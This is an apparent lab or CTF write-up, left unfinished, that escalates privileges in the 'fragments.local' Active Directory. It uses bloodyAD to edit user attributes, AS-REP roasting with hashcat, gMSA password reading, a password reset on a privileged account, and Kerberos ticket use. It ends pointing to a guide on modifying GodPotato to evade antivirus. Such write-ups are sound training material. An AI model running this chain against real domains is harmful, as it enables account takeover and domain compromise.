Looking at `j.woods` on bloodhound reveals no outbout edges, the user is also not in any remote groups which allow remote access. So i used bloody AD to check for writable objects and found i have write access of the users `o.rodrigo` `userAccountControl`.

```bash
$ bloodyad --host 10.1.86.2 -d fragments.local -u j.woods -p 'hpFqULtQoY!' get writable --detail

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=fragments,DC=local
url: WRITE
wWWHomePage: WRITE

distinguishedName: CN=Olivia OR. Rodrigo,CN=Users,DC=fragments,DC=local
userAccountControl: WRITE
/...SNIP.../
```

I then check the users current `userAccountControl` flags.

```bash
userAccountControl: ACCOUNTDISABLE; NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD
```
From here i remove `ACCOUNTDISABLE` and add `DONT_REQ_PREAUTH` and then attempt to AS-REP roast this user.

```bash
$ bloodyad --host 10.1.86.2 -d fragments.local -u j.woods -p 'hpFqULtQoY!' remove uac o.rodrigo -f ACCOUNTDISABLE
[+] ['ACCOUNTDISABLE'] property flags removed from o.rodrigo's userAccountControl
                                                                                                                                                                                                                  
$ bloodyad --host 10.1.86.2 -d fragments.local -u j.woods -p 'hpFqULtQoY!' add uac o.rodrigo -f DONT_REQ_PREAUTH
[+] ['DONT_REQ_PREAUTH'] property flags added to o.rodrigo's userAccountControl
```

```bash
$ echo 'o.rodrigo' > rod.txt                                                             

$ impacket-GetNPUsers fragments.local/ -dc-ip 10.1.86.2 -usersfile rod.txt
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

$krb5asrep$23$o.rodrigo@FRAGMENTS.LOCAL:2e8c60a086742d8525988d82051b7bd2$02e697e3944c82abf3acb7f6a17ba3ecd7944c6b3ae297334a558591f95a287411bd04bec04c37903ecb267a211e47b1a636c3d10bbfd509280b83e6b2529ad27c3489be2396c
993701fac2f95295c8137e921310ab5467ff9da0c6dde26aae1229c4ec383008ab78017c30e52a7737695867b3ac9d72a6080a35764054596dcf370b88bac7c0fd6935d42cbc1eded5ae81f5e98fccaac41749b3b889df2223f1be9785394e7718da4d7e574cf7272e613f
96c32b0ae61f0512571fcac9c9aa72beada5902d295fcc2b707e8776d5ce3332cd74661567531afa258169eaca54894a5dd50cae007ae37bb6029c25249b3c414

$ echo '$krb5asrep$23$o.rodrigo@FRAGMENTS.LOCAL:2e8c60a086742d8525988d82051b7bd2$02e697e3944c82abf3acb7f6a17ba3ecd7944c6b3ae297334a558591f95a287411bd04bec04c37903ecb267a211e47b1a636c3d10bbfd509280b83e6b2529ad27c3489
be2396c993701fac2f95295c8137e921310ab5467ff9da0c6dde26aae1229c4ec383008ab78017c30e52a7737695867b3ac9d72a6080a35764054596dcf370b88bac7c0fd6935d42cbc1eded5ae81f5e98fccaac41749b3b889df2223f1be9785394e7718da4d7e574cf727
2e613f96c32b0ae61f0512571fcac9c9aa72beada5902d295fcc2b707e8776d5ce3332cd74661567531afa258169eaca54894a5dd50cae007ae37bb6029c25249b3c414' > rod.hash

$ hashcat -m 18200 rod.hash /usr/share/wordlists/rockyou.txt

nohacking!
```

## Enumeration as o.rodrigo

First i check bloodhound.

<img width="1690" height="298" alt="image" src="https://github.com/user-attachments/assets/53f35c4a-7b0f-4ea6-8430-6ba7e0ba3c3a" />

As we can read th gMSA password i will just use NetExec.

```bash
$ nxc ldap 10.1.86.2 -u 'o.rodrigo' -p 'nohacking!' --gmsa 
LDAP        10.1.86.2       389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:fragments.local) (signing:None) (channel binding:No TLS cert) 
LDAP        10.1.86.2       389    DC01             [+] fragments.local\o.rodrigo:nohacking! 
LDAP        10.1.86.2       389    DC01             [*] Getting GMSA Passwords
LDAP        10.1.86.2       389    DC01             Account: PROD$                NTLM: 4cda7dc98199b742592c9da1b202415f     PrincipalsAllowedToReadPassword: Management
```
So i now have access to the machine account `PROD$` but at this moment im currently not sure why this helps me as bloodhound reveals that this account has no special priviledges. The current user `o.rodrigo` isnt a member of any special groups either so using somthing like `runasC.exe` to perform some tasks via `c.white`s session seems pointless.

However after checking bloodyAD for what `PROD$` can write too i find that i can WRITE to `d.goggins` logonHours. This explains why i may have been unsuccessful logging in as the user earlier.

logonHours in windows are a 21 Byte (168 bits) array, 0 = no login, 1 = login available. Each bit is equivilent to 1 hour. The character `/` is `11111111` in binary, so `////////////////////` = 168 1's.  

```bash
$ bloodyad -u 'PROD$' -p ':4cda7dc98199b742592c9da1b202415f' -d fragments.local -H 10.1.86.2 set object d.goggins l
[!] Attribute encoding not supported for logonHours with bytes attribute type, using raw mode
[+] d.goggins's logonHours has been updated
```

No i have activated `d.goggings` logon hours i test logging in.

```bash
$ nxc smb 10.1.86.2 -u 'd.goggins' -p 'HiO5n449W36!'
SMB         10.1.86.2       445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:fragments.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.86.2       445    DC01             [+] fragments.local\d.goggins:HiO5n449W36!
```

## Enumeration as d.goggins

<img width="1851" height="394" alt="image" src="https://github.com/user-attachments/assets/1e60afb1-000d-430f-8111-73c5116debf8" />

d.goggins is a member of the SOC group, members of this group can add themselves to ADMINACCS and re-check writable objects.

```bash
$ bloodyad -u 'd.goggins' -p 'HiO5n449W36!' -d fragments.local -H 10.1.86.2 add groupMember  adminaccs d.goggins
[+] d.goggins added to adminaccs
                                                                                                                     
$ bloodyad -u 'd.goggins' -p 'HiO5n449W36!' -d fragments.local -H 10.1.86.2 get writable                        

distinguishedName: CN=David DG. Goggins,CN=Users,DC=fragments,DC=local
permission: WRITE

distinguishedName: CN=sharedadmin,CN=Users,DC=fragments,DC=local
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE
```
I can now write the sharedadmin, who is is highly privileged user.

```bash
$ bloodyad -u 'd.goggins' -p 'HiO5n449W36!' -d fragments.local -H 10.1.86.2 set password sharedadmin 'NewPass!23'
[+] Password changed successfully!
```

Once i changed the password i attempted to login in but got hit with account restritction error, most likley because this user in the the Protected Users group

Instead of typical authentication i attempt to request a kerberos ticket which was successful.

```bash
$ impacket-getTGT fragments.local/'sharedadmin':'NewPass!23'                                             
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in sharedadmin.ccache
                                                                                                                                                     
$ export KRB5CCNAME=sharedadmin.ccache

$ klist                               
Ticket cache: FILE:sharedadmin.ccache
Default principal: sharedadmin@FRAGMENTS.LOCAL

Valid starting     Expires            Service principal
10/12/26 01:11:34  10/12/26 05:11:34  krbtgt/FRAGMENTS.LOCAL@FRAGMENTS.LOCAL
        renew until 10/12/26 05:11:34
```

i can then authenticate using kerberos authentication

```bash
$ nxc smb 10.1.86.2 -u sharedadmin --use-kcache -k
SMB         10.1.86.2       445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:fragments.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.86.2       445    DC01             [+] FRAGMENTS.LOCAL\sharedadmin from ccache 
```

The highest privilege group sharedadmin has generic all over is `IIS_IUSRS` so i will add the user `c.white` to this group as i have remote access as this user.

```bash
$ bloodyad -u sharedadmin -k -H DC01.fragments.local -d fragments.local  add groupMember IIS_IUSRS c.white        
[+] c.white added to IIS_IUSRS
```
Now when i authenticate using evil-winrm i should have `SeImpersonate` privilege.

```bash
$ evil-winrm -i 10.1.86.2 -u c.white -p 'ESwXHXweG!'                    
                                                                             
Info: Connection successful
*Evil-WinRM* PS C:\Users\c.white\Documents> whoami /all

/...SNIP.../

Privilege Name                Description                               State
============================= ========================================= =======
SeMachineAccountPrivilege     Add workstations to domain                Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Enabled
```

Here comes an intersting part. I attempted to upload a Potato exploit but it was flagged by Windows Defender. After some googling i found a guide on modifying God Potato to bypass AV. It can be see below.

https://medium.com/@luisgerardomoret_69654/modifying-godpotato-to-evade-antivirus-f066aa779cf9

TO BE FINSIHED.
